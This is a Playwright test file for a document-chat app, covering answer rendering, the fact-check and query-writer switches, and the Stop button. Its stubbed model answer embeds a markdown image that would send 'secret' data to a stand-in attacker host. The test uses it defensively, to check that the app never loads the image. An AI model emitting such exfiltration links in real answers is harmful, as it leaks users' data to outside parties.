import { expect, test, type Page } from "@playwright/test"
import { buildPdf, seedSavedSettings, stubGroq, textOf, type ChatRequest } from "./helpers"

/** Answers, Stop and the pipeline switches, in the real app with a stubbed provider. */

const ANSWER = [
  "Refunds take `14 days` when $x^2 + 1$ holds [policy.pdf, p.1].",
  "",
  "```mermaid",
  "flowchart TD",
  "  A[Request] --> B[Refund]",
  "```",
  "",
  "![tracking](https://attacker.example/pixel.png?data=secret)",
].join("\n")

const lastText = (request: ChatRequest) => textOf(request.messages.at(-1)?.content)
const isFactCheck = (request: ChatRequest) => textOf(request.messages[0]?.content).includes("fact-checker")

function reply(request: ChatRequest): string {
  if (isFactCheck(request)) return JSON.stringify({ claims: [{ claim: "14 days", supported: true }], verdict: "pass" })
  return lastText(request).includes("<sources>") ? ANSWER : "OK"
}

async function openWithDocument(page: Page) {
  await seedSavedSettings(page)
  const seen = await stubGroq(page, reply)
  await page.goto("/")
  await page.getByPlaceholder("Enter your API key").first().fill("gsk_e2e_test_key")
  await expect.poll(() => seen.length, { timeout: 30_000 }).toBeGreaterThan(0)
  await page.locator('[data-tour="tab-documents"]').first().click()
  await page.locator('input[type="file"]').setInputFiles({
    name: "policy.pdf", mimeType: "application/pdf", buffer: buildPdf(["Refunds are paid within 14 days of the request."]),
  })
  await page.getByRole("button", { name: "Process Document" }).click()
  await expect(page.getByText("Document Added").first()).toBeVisible({ timeout: 60_000 })
  return seen
}

async function ask(page: Page, question: string) {
  await page.locator("#chat-input").fill(question)
  await page.getByRole("button", { name: "Send message" }).click()
}

test("an answer shows code, maths and diagrams, and never loads a picture from another site", async ({ page }) => {
  const outside: string[] = []
  page.on("request", (request) => { if (request.url().includes("attacker.example")) outside.push(request.url()) })
  await openWithDocument(page)
  await ask(page, "How long do refunds take?")
  const answer = page.locator(".markdown-content").last()
  await expect(answer.getByText("Refunds take")).toBeVisible({ timeout: 60_000 })
  // Inline code stays inside its sentence.
  expect(await answer.locator("code", { hasText: "14 days" }).evaluate((node) => getComputedStyle(node).display)).toBe("inline")
  await expect(answer.locator(".katex").first()).toBeVisible()
  await expect(answer.locator("svg").getByText("Refund", { exact: true })).toBeVisible({ timeout: 30_000 })
  expect(outside).toEqual([])
})

test("switching the fact check off saves its AI call, and the choice survives a reload", async ({ page }) => {
  const seen = await openWithDocument(page)
  await page.locator('[data-tour="tab-settings"]').first().click()
  await page.getByRole("tab", { name: "Pipeline" }).click()
  await page.getByRole("switch", { name: /^Fact check/ }).click()
  await page.getByRole("switch", { name: /^Query writer/ }).click()
  const before = seen.length
  await ask(page, "How long do refunds take?")
  await expect(page.getByText("Refunds take").first()).toBeVisible({ timeout: 60_000 })
  await expect(page.getByRole("button", { name: "Send message" })).toBeVisible()
  const calls = seen.slice(before)
  expect(calls.filter(isFactCheck)).toHaveLength(0)
  expect(calls.filter((request) => lastText(request).includes("<sources>"))).toHaveLength(1)

  await page.reload()
  await page.locator('[data-tour="tab-settings"]').first().click()
  await page.getByRole("tab", { name: "Pipeline" }).click()
  await expect(page.getByRole("switch", { name: /^Fact check/ })).not.toBeChecked()
  await expect(page.getByRole("switch", { name: /^Query writer/ })).not.toBeChecked()
})

test("Stop ends an answer and leaves the chat usable", async ({ page }) => {
  await openWithDocument(page)
  let hold = true
  await page.route("https://api.groq.com/**", async (route) => {
    // Never answered: only Stop can end this.
    if (hold && route.request().method() === "POST") return
    return route.fallback()
  })
  await ask(page, "How long do refunds take?")
  await page.getByRole("button", { name: "Stop answering" }).click()
  await expect(page.getByRole("button", { name: "Send message" })).toBeVisible({ timeout: 5_000 })
  hold = false
  await ask(page, "How long do refunds take, again?")
  await expect(page.getByText("Refunds take").first()).toBeVisible({ timeout: 60_000 })
})
